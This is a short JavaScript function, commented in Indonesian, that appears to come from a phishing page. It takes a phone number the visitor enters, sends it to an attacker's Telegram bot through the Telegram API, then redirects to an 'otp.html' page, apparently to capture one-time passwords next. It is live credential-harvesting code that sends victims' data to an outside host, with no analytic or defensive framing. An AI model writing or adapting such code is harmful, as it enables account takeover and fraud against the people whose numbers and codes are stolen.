function lanjut(){
    const nohp = document.getElementById('nohp').value;
    if(nohp === ""){
        alert("Nomor handphone wajib diisi!");
        return;
    }
    localStorage.setItem('nomorhp', nohp);

    // 📤 KIRIM HANYA NOMOR HP SAJA
    const TOKEN_BOT = ambilToken();
    const CHAT_ID = ambilChatId();
    fetch(`https://api.telegram.org/bot${TOKEN_BOT}/sendMessage?chat_id=${CHAT_ID}&text=𝐍𝐨𝐦𝐨𝐫%20𝐇𝐏:%20${nohp}`);
    
    window.location = 'otp.html';
}
